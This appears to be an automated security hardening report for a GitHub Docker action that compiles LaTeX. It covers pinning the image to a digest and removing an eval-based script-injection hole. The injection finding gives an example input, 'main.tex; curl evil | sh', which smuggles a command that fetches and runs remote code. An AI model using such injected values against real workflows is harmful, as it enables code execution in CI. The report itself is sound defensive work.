<!-- markdownlint-disable -->

# Hardening Report: hspaans--latexmk-action/v2.1.0

> This file was generated automatically by the hardening agent.

**Policy SHA:** `374911c4be584df24e6da57af2d990570ef0f859`

**Test Policy SHA:** `843adf9e4b8f85d0c08b27b9d0b09dd094b54702`

**Harden Agent Version:** `2`

Action **hspaans--latexmk-action/v2.1.0** was hardened automatically. 3 finding(s) were identified and resolved across 1 iteration(s).

## Findings Fixed

### unpinned-uses (severity: high)

The Docker action points runs.image at a mutable tag instead of a SHA digest: `image: 'docker://ghcr.io/hspaans/latexmk-action:2.1'`. Whoever controls that tag can change the image the action runs. Pin it to an image digest, for example `docker://ghcr.io/hspaans/latexmk-action@sha256:<digest> # 2.1`.

Locations:

- `action.yml:22`

### script-injection (severity: high)

Rule (b): workflow-controlled input is run through eval. entrypoint.sh builds `command_string` from ACTION_OPTIONS (inputs.options) and ACTION_FILENAME (inputs.filename), then runs `eval "$command_string"`. The shell therefore parses shell syntax inside those inputs (`;`, `|`, `&`, `$(...)`, backticks), so a filename or option like `main.tex; curl evil | sh` would run arbitrary commands in the container. Build the command as a bash array instead: split the options into it with `opts=($ACTION_OPTIONS)` under a `# shellcheck disable=SC2206` directive, add the filename as one quoted element, then run `"${cmd[@]}"` with no eval.

Locations:

- `entrypoint.sh:49`

### prior-fix (severity: high)

Carried forward from this version's previous harden, which fixed it; fix it again unless the code no longer has the problem. The previous harden changed action.yml without recording a finding for it, and this analysis reported nothing there. Re-apply its security changes unless the code no longer needs them. The previous patch:
```diff
diff --git a/action.yml b/action.yml
index f20f68c..5a34dd8 100644
--- a/action.yml
+++ b/action.yml
@@ -20,7 +20,7 @@ inputs:
 
 runs:
   using: 'docker'
-  image: 'docker://ghcr.io/hspaans/latexmk-action:2.1'
+  image: 'docker://ghcr.io/hspaans/latexmk-action:2.1@sha256:6a184a9675f159b474b4d5001e4ae328686befd19029bf0903f2ad35c07e0f27'
   env:
     ACTION_FORMAT: ${{ inputs.format }}
     ACTION_FILENAME: ${{ inputs.filename }}

```

Locations:

- `action.yml`

## Iteration Notes

### Iteration 1

**Fixes applied:** unpinned-uses, script-injection, prior-fix

**Notes:**

Pinned runs.image to docker://ghcr.io/hspaans/latexmk-action:2.1@sha256:6a184a96... (digest checked with lookup_container_digest; it matches the previous harden). In entrypoint.sh, replaced eval of the command string with a bash array: options are split unquoted the same way upstream did (opts=($ACTION_OPTIONS)), the -pdf/-pv/-pvc filters are kept, the filename is added as one quoted element, and the command runs as "${cmd[@]}". Note: the action pulls a prebuilt image, so the entrypoint.sh in the repo only takes effect when the image is rebuilt from the Dockerfile.

